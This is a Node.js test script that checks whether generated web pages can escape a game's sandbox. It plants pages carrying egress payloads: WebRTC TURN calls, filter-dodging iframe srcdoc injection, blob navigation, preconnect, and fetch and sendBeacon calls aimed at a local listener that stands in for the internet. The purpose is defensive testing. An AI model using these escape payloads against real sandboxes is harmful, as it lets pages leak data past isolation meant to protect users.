// Tries every way out of the seal that we know of, in the game's own frame, in the hidden check and in a saved copy,
// against a listener on this computer's network address that stands in for the internet.
// node test/seal.mjs     Needs Playwright (npm install in app/) and an installed Chrome. About half a minute.
import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
import { createGame } from '../server/game.mjs';
import { checkPage, chromePath, closeBrowser } from '../server/chrome.mjs';

const ip = Object.values(os.networkInterfaces()).flat().find((i) => i.family === 'IPv4' && !i.internal)?.address;
if (!ip) { console.log('No network address to listen on: skipped.'); process.exit(0); }
let got = [];
const udp = dgram.createSocket('udp4').on('message', () => got.push('udp')); await new Promise((r) => udp.bind(0, ip, r));
const tcp = net.createServer((c) => { got.push('tcp'); c.destroy(); }); await new Promise((r) => tcp.listen(0, ip, r));
const out = `${ip}:${tcp.address().port}`, rtc = `function go(W){const c=new (W.RTCPeerConnection||W.webkitRTCPeerConnection)({iceServers:[{urls:'turn:${ip}:${udp.address().port}?transport=udp',username:'CANARY',credential:'x'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o));}`;
const inner = JSON.stringify(`<script>${rtc}go(window)</` + 'script>').replace(/script/g, 'scr"+"ipt');
const WAYS = {
  webrtc: 'go(window)', srcdoc: `const f=document.createElement('iframe');f.srcdoc=${inner};document.body.append(f)`, namespaced: `const f=document.createElementNS('http://www.w3.org/1999/xhtml','x:iframe');f.setAttribute('srcdoc',${inner});document.body.append(f)`,
  html: `document.body.innerHTML='<ifr'+'ame srcdoc="'+${inner}.replace(/"/g,'&quot;')+'"></ifr'+'ame>'`, write: `document.write('<ifr'+'ame srcdoc="'+${inner}.replace(/"/g,'&quot;')+'"></ifr'+'ame>')`,
  builtin: `class X extends HTMLIFrameElement{};customElements.define('x-y',X,{extends:'iframe'});const f=new X();f.srcdoc=${inner};document.body.append(f)`,
  preconnect: `const l=document.createElement('link');l.rel='preconnect';l.href='http://${out}';document.head.append(l)`, fetch: `fetch('http://${out}/').catch(()=>{});new Image().src='http://${out}/i.png';navigator.sendBeacon('http://${out}/')`,
  blob: `location.href=URL.createObjectURL(new Blob([${inner}],{type:'text/html'}))`, local: `location.href='http://127.0.0.1:${tcp.address().port}/?CANARY'`,
};
const page = (k) => `<!doctype html><html><head><title>${k}</title><link rel="preconnect" href="http://${out}"></head><body><p>${k}</p><iframe srcdoc="${inner.slice(1, -1).replace(/"/g, '&quot;')}"></iframe><script>${rtc}\ntry{${WAYS[k]}}catch(e){document.title='refused'}</script></body></html>`;

const home = fs.mkdtempSync(path.join(os.tmpdir(), 'team-seal-')), ids = {};
for (const k of Object.keys(WAYS)) {
  const id = `w${Buffer.from(k).toString('hex').padEnd(10, '0').slice(0, 10)}`; ids[k] = id;
  fs.mkdirSync(path.join(home, `.ambition-team/work/${id}/v1`), { recursive: true });
  fs.writeFileSync(path.join(home, `.ambition-team/work/${id}/work.json`), JSON.stringify({ id, who: 'designer', format: 'page', title: k, state: 'ready', version: 1, madeAt: '2026-12-01', rulesUsed: [] }));
  fs.writeFileSync(path.join(home, `.ambition-team/work/${id}/v1/index.html`), page(k));
}
const game = await createGame({ home, quiet: true }), { chromium } = createRequire(path.join(import.meta.dirname, '../../app/'))('playwright');
const browser = await chromium.launch({ executablePath: chromePath() }), list = await (await fetch(`${game.url.replace('/?', '/api/work?')}`)).json(), failed = [];
const settle = () => new Promise((r) => setTimeout(r, 900));
try {
  for (const w of list) {
    const k = w.title, c = await browser.newContext({ acceptDownloads: true }), p = await c.newPage();
    got = []; await p.goto(game.url); await p.evaluate((u) => { const f = document.createElement('iframe'); f.sandbox = 'allow-scripts allow-pointer-lock'; f.src = u; document.body.append(f); }, w.url); await settle();
    if (got.length) failed.push(`${k} in the game: ${got}`);
    got = []; const copy = path.join(home, `${k}.html`); fs.writeFileSync(copy, Buffer.from(await (await fetch(game.url.replace('/?', `/api/work/${w.id}/copy?`))).arrayBuffer())); await p.goto(`file://${copy}`); await settle();
    if (got.length) failed.push(`${k} saved: ${got}`);
    got = []; const r = await checkPage(w.url, 'page'); await settle();
    if (got.length) failed.push(`${k} in the check: ${got}`); else if (!['webrtc', 'srcdoc', 'html', 'write', 'builtin', 'namespaced', 'blob'].includes(k) && !r.network.length) failed.push(`${k}: the check did not say it reached out`);
    await c.close();
  }
  const tab = await browser.newPage(); assert.equal((await tab.goto(list[0].url)).status(), 403, 'a made page is not opened as a page of its own'); await tab.close();
  assert.deepEqual(failed, []); console.log(`Nothing got out: ${list.length} ways, three places each.`);
} finally { await browser.close(); await closeBrowser(); await game.close(); udp.close(); tcp.close(); fs.rmSync(home, { recursive: true, force: true }); }
process.exit(0);
